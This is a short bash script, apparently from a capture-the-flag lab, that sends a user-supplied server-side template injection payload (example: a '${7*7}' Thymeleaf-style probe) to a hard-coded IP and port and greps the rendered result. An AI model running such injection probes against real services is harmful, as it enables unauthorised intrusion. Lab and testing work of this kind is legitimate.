#!/bin/bash
# Invia un payload GREZZO nel parametro "text" per testare la sintassi SSTI
# Uso: ./07_ssti_test.sh '__${7*7}__::.x'
TARGET="${TARGET:-http://154.57.164.82:30146}"
PAYLOAD="${1}"

if [[ -z "${PAYLOAD}" ]]; then
  echo "Uso: ${0} '<payload>'"
  exit 1
fi

echo "[*] Payload: ${PAYLOAD}"
echo "-----------------------------------"
# estrae solo il contenuto dell'h2 per leggere il risultato piu' facilmente
curl -sk "${TARGET}/" --data-urlencode "text=${PAYLOAD}" \
  | grep -o '<h2 class="fire">.*</h2>'
echo "-----------------------------------"
